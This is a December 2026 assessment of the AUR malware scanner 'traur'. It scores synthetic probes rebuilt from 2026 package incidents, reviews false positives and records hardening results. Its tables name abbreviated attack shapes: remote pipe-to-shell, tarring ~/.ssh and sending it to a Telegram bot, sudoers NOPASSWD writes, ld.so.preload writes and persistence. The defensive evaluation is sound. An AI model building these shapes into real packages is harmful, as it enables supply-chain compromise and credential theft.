# traur assessment, December 2026

Baseline: `main` at `db75664` (v0.6.3). All numbers below were measured on 2026-12-06 with
`target/release/traur`. Incident research: [research/aur-incidents-2026.md](research/aur-incidents-2026.md).

## Summary

- The test suite is green (557 unit + integration tests; the 7-case malicious and 46-case benign
  corpus all pass). The corpus is now too small and too friendly: it does not contain the shapes
  that actually shipped in 2026, so it passes while real 2026 payloads score TRUSTED.
- **Recall against 2026 incidents is poor.** Of 17 probes rebuilt from 2026 incident write-ups,
  **0 reach MALICIOUS, 9 score TRUSTED or OK-80+**. The one real malicious revision recovered
  from the AUR mirror (`storageexplorer-bin`, Aug 2026) scores **100 TRUSTED**.
- **The largest single cause is a regression introduced by the false-positive work**: declaring
  `nodejs`/`npm`/`bun` in `depends` demotes an install-time `npm install` to a non-scoring Fact.
  Atomic Arch (≈1,500–1,900 packages) did exactly that.
- Precision on the classic download-exec gate is now good, with one confirmed false positive class
  (issue #40, `| awk`).
- Both open bug reports reproduce live.

## Open issues

| # | Status | Root cause |
|---|---|---|
| #40 `SA-PIPE-DOWNLOAD-EXEC` on `curl -sIL … \| awk '{print $2}'` | reproduced live, MALICIOUS | `awk`/`gawk`/`mawk`/`nawk` are in `INTERPRETERS` (`src/features/pipe_chain_analysis/mod.rs:40`), and HEAD-only downloads (`-I`, `--head`, `--spider`) are not distinguished. Duplicate emission: the same line is reported twice (overlapping statement ranges). |
| #39 `P-INSTALL-UNRESOLVED` on `install=$pkgname.install` | reproduced live (`google-chrome` 77) | `read_install_script()` in `src/shared/aur_git.rs` does not expand `$pkgname`, returns early, and skips the fallback. The corpus case passes only because `--dir` uses `local_scan`, which does expand; the clone path used by `scan <pkg>` and the hook has no test. |
| #26 "abandoned?" | answered by maintainer | Close once fixes ship; a fork shipping malware (`consav121/traur`) impersonated the project. |

## Probe results

Probes are synthetic package directories scanned with `traur scan --dir`. Offline mode does not
run metadata, maintainer, git-history or diff features, so real scores for takeovers would be
somewhat lower; none of those features can gate, so the tier ceiling stands.

### 2026 incident shapes

| Probe | Incident | Score | Tier | What fired |
|---|---|---:|---|---|
| `.install`: `npm install atomic-lockfile`, `depends=(nodejs npm)` | Atomic Arch wave 1 | 100 | TRUSTED | npm install demoted to Fact; IOC rule is PKGBUILD-only |
| `.install`: `npm install crypto-javascript` | plex-media-player | 71 | OK | install npm |
| `.install`: `bun install js-digest lockfile-js`, `depends=(bun)` | Atomic Arch wave 2 | 100 | TRUSTED | demoted |
| shipped ALPM `.hook` `Exec = sh -c 'bun add nextfile-js'` | Atomic Arch wave 2 | 100 | TRUSTED | P-PACMAN-HOOK as Fact |
| `b''u''n${IFS}add`, `$'\x62\x75\x6e'` | Atomic Arch wave 3 | 55 | SKETCHY | IFS, ANSI-C hex; not deobfuscated then re-matched |
| `post_install` appends to `/home/*/.bashrc` | rc-file defacement | 100 | TRUSTED | nothing |
| committed ELF `validator`, `sudo "$srcdir/validator"` in build | July ELF wave | 100 | TRUSTED | nothing |
| duplicate `source=( 'optimizer' )` + committed ELF | storageexplorer-bin | 100 | TRUSTED | nothing |
| **real** `storageexplorer-bin` revision `031bed62f6` (AUR mirror) | storageexplorer-bin | 100 | TRUSTED | checksum mismatch demoted to Fact |
| `install=.xsnow.install`, `torsocks curl …onion -o /usr/lib/x; setsid` | xsnow | 55 | SKETCHY | binary download |
| `tailscale up --ssh`, sshd `PermitRootLogin`, NOPASSWD wheel, `chmod u+s`, `journalctl --vacuum` | hyprland-fixes | 64 | OK | sudoers only |
| `sudo ./setup` in `package()` | gentor | 100 | TRUSTED | nothing |
| `useradd -G wheel` + `chpasswd` hardcoded + `PasswordAuthentication yes` | x11-qemu-validation | 80 | OK | persistence |
| top-level `bash <(curl 'https://web.archive.org/web/https://gitflic.ru/…')` in `.install` | yyay typosquats | 80 | OK | install curl; `bash <(curl)` not a gate |
| `curl http://<ip>/prod.bin -o /usr/lib64/lib….so; setsid … &` | mdbtools (2025) | 100 | TRUSTED | nothing |
| `patches::git+https://github.com/<other-org>/…` then `bash ./apply.sh` | CHAOS RAT (2025) | 100 | TRUSTED | nothing |
| `.install` writes `/usr/bin/<app>` wrapper running `python -c "$(curl …)"` | fake Chrome (2025) | 55 | SKETCHY | heredoc body is data |
| `.install`: `Restart=always`/`RestartSec=30` unit, `enable-linger`, `@reboot` cron | DirtyBlanket | 80 | OK | persistence |

### Generic attack shapes (46 probes)

Caught as MALICIOUS: pipe to shell through wget/curl/xargs/awk-`system`, var concat, quote
split, hex/gzip/openssl decode chains, `source <(curl)`, `/dev/tcp`, split-package payload,
install-script pipe-to-shell, persistence + pipe-to-shell, shipped `.service`/`.hook` with
`curl | sh`.

Missed or under-scored:

| Shape | Score | Tier |
|---|---:|---|
| `bash -c "$(curl -fsSL …)"` | 100 | TRUSTED |
| `curl -o x; chmod +x x; ./x &` on separate lines | 73 | OK |
| `curl -o /tmp/x; . /tmp/x` | 100 | TRUSTED |
| `python3 -c "…exec(u.urlopen(…).read())"` (aliased import) | 55 | SKETCHY |
| `python3 -c "exec(base64.b64decode(…))"` | 55 | SKETCHY |
| `perl -MLWP::Simple -e 'eval get(…)'` | 100 | TRUSTED |
| `node -e "…https.get(…eval(d))"` | 82 | TRUSTED |
| `printf '\x63\x75…' \| sh`, `rev \| sh` | 68–73 | OK |
| `eval "$(echo … \| base64 -d)"` | 55 | SKETCHY |
| `/etc/ld.so.preload` write (PKGBUILD or `.install`) | 100 | TRUSTED |
| `tar ~/.ssh ~/.gnupg \| base64` then `curl -F` to `api.telegram.org/bot` | 100 | TRUSTED |
| browser profile tar + `curl -T` | 68 | OK |
| Discord webhook POST of token grep | 55 | SKETCHY |
| `NOPASSWD: ALL` into `/etc/sudoers` | 64 | OK |
| `source=("setup.sh::https://pastebin…")` then `bash setup.sh` | 77 | OK |
| `pip install --user`, `npm install -g <pkg>`, `git clone … && bash x.sh` | 100 | TRUSTED |
| xmrig with pool and wallet | 68 | OK |
| eBPF load from `.install` | 59 | SKETCHY |
| `~/.config/autostart` from `.install` | 73 | OK |

Telegram's bot-API rule exists only in the install-script section; `ld.so.preload` has no rule
(only `LD_PRELOAD=`).

### Benign look-alikes (18 probes)

17 of 18 stay TRUSTED/OK: `curl | jq`, `curl | tar`, `curl | gpg --import`, `wget | xz -d`,
`--spider`, `curl | sha256sum -c`, common `.install` housekeeping, npm/cargo/go/python builds,
service and hook installs, `setcap cap_net_raw`, `/etc/shells` append, git submodules.
The one failure is #40 (`curl -sIL | … | awk '{print $2}'` → MALICIOUS).

## Live benchmark

`traur bench --count 600 --jobs 8` on the 600 most recently modified AUR packages (2026-12-06).
365 scanned; **235 (39%) failed to clone** with `TLS connect error: unexpected eof` — the AUR
throttles at this rate, and after the run it refused all TLS connections from this host for a
while. Of the 365 scanned:

| Tier | Count |
|---|---:|
| TRUSTED | 331 (90.7%) |
| OK | 22 (6.0%) |
| SKETCHY | 9 (2.5%) |
| SUSPICIOUS | 0 |
| MALICIOUS | 2 (0.5%) |
| Inconclusive | 1 |

Every flagged package was reviewed by hand. **None is malicious; all 12 are false positives or
tooling bugs:**

| Package | Tier | Cause |
|---|---|---|
| `wirecat-tg-cli`, `opencode-browse-bin` | MALICIOUS | `curl registry.npmjs.org/… \| python3 -c 'json.load(sys.stdin)…'` in `pkgver()`. An interpreter given an inline program (`-c`, `-e`, awk program) reads stdin as **data**. Same class as #40. |
| `opencode-browse-bin`, `solana-dev`, `jlink-software-and-documentation`, `ocsinventory-agent3`, `ocsinventory-agent3-bin`, `deepseek-harness-bin-autotrack` | SKETCHY / contributes | `P-INSTALL-UNRESOLVED` although the `.install` file is in the repo (#39). 6 of 12 flagged packages. |
| `teams-for-linux`, `vega-nostr`, `vega-nostr-git` | SKETCHY | `npm install` in `build()` plus `G-DOWNLOAD-NODE`; npm not in `makedepends` (packaging sloppiness, not intent). |
| `python2` | SKETCHY | `SA-VAR-CONCAT-CMD` resolving to `python2` plus `G-LD-LIBRARY-PATH` in `check()`. |
| `firefox-nightly-i18n-kab` | Inconclusive | Broken cached clone (see finding 10). |

Benign false-positive rate at SKETCHY+: **~3.3%**, at MALICIOUS: **0.5%**. Removing the two
inline-program cases and #39 would bring SKETCHY+ to ~1.4% and MALICIOUS to 0.

## Structural findings

1. **Fact demotion is keyed on the wrong thing.** `contextual_facts.rs` treats "npm is declared"
   as proof an npm install is benign. That is reasonable in `build()` against the package's own
   source tree, never in a `.install` scriptlet (root, post-install, `cd /tmp`), and never for a
   named third-party package. Same issue for `P-PACMAN-HOOK` and `P-CHECKSUM-MISMATCH`: the hook
   file and the extra source entry are exactly where 2026 payloads lived.
2. **IOC rules are section-scoped.** `P-NPM-ATOMIC-ARCH-NAMES` (PKGBUILD only),
   `P-TELEGRAM-BOT` (install only). Indicators should be surface-independent.
3. **Committed binaries are invisible.** The July–Sept 2026 ELF wave (89+ packages, `fsearch-bin`
   live ~2 months) used ELF files committed to the AUR repo. traur never inspects file types in
   the package directory.
4. **No privilege-escalation check inside makepkg functions.** `sudo`/`doas`/`pkexec`/`run0`
   in `prepare/build/check/package` never has a legitimate purpose and works silently when sudo
   credentials are cached by the AUR helper.
5. **Backdoor-access writes from scriptlets score as capabilities.** useradd + chpasswd,
   NOPASSWD, sshd config edits, Tailscale `--ssh`, SUID, log wiping: each alone is weak, together
   they are a composition that should gate.
6. **Install-scriptlet structure is not checked**: top-level code outside `pre_/post_` functions,
   dot-prefixed install files, a newly added scriptlet, heredoc bodies written to executable
   paths.
7. **`bash <(curl …)` and `bash -c "$(curl …)"` are not compositions**, though `source <(curl)` is.
8. **Downloaded-to-path-then-run is not linked across lines** (`-o X`, `chmod +x X`, `X &`).
9. **No CI workflow** runs tests on PRs (only `release.yml`).
10. **Stale-cache fail-open in `ensure_repo()`** (`src/shared/aur_git.rs`). If `.git` exists,
    `git pull --ff-only` is run and its failure is ignored, so the scan proceeds on the
    previously cached PKGBUILD. Under throttling or a network fault the hook can score the old,
    clean revision while the helper installs the new one: exactly the window an orphan-takeover
    update lives in. A clone interrupted by the timeout also leaves a broken `.git` that is
    reused forever (`firefox-nightly-i18n-kab`) until `traur clean`.
11. **Interpreter-sink classification ignores inline programs.** `python3 -c '<prog>'`,
    `perl -e`, `node -e`, `awk '<prog>'` read piped input as data. The sink should be treated
    as executing its input only when the inline program contains `exec`/`eval`/`system`/
    `compile`/`require` of stdin, or when no inline program is given.

## After the 2026 hardening (branch `harden-2026-incidents`)

Measured 2026-12-06 with the same binaries and inputs.

| Measure | v0.6.3 | After |
|---|---|---|
| 2026 incident probes reaching MALICIOUS | 0 / 17 | 16 / 17 (CHAOS RAT git source needs live metadata) |
| Real `storageexplorer-bin` malicious revision | 100 TRUSTED | MALICIOUS (`P-COMMITTED-EXECUTABLE`) |
| Offline benign sweep (672 packages): MALICIOUS outside the compromise list | — | 1 (`tensamin-git`, real `sudo npm i -g` in build) |
| Live bench, 300 most recent packages (`--jobs 3`, 0 clone failures) | — | 285 TRUSTED, 12 OK, 2 SKETCHY, 0 SUSPICIOUS, 1 MALICIOUS |

Live bench flags, reviewed by hand:

| Package | Tier | Cause |
|---|---|---|
| `codenomad-bin` | MALICIOUS | `B-MALICIOUS-LIST`: on the public compromise list (correct) |
| `ceph-common` | SKETCHY | pre-existing `P-SUDOERS-MOD` regex plus a "malware" keyword in comments; not a gate |
| `zalo-for-linux-git` | SKETCHY | build-time npm install plus `G-DOWNLOAD-NODE`; packaging sloppiness |

Benign SKETCHY+ rate on the live bench: 1.0% (from ~3.3%), MALICIOUS outside the compromise
list: 0 (from 0.5%). Every false positive fixed along the way is a case in `tests/corpus/benign/`.
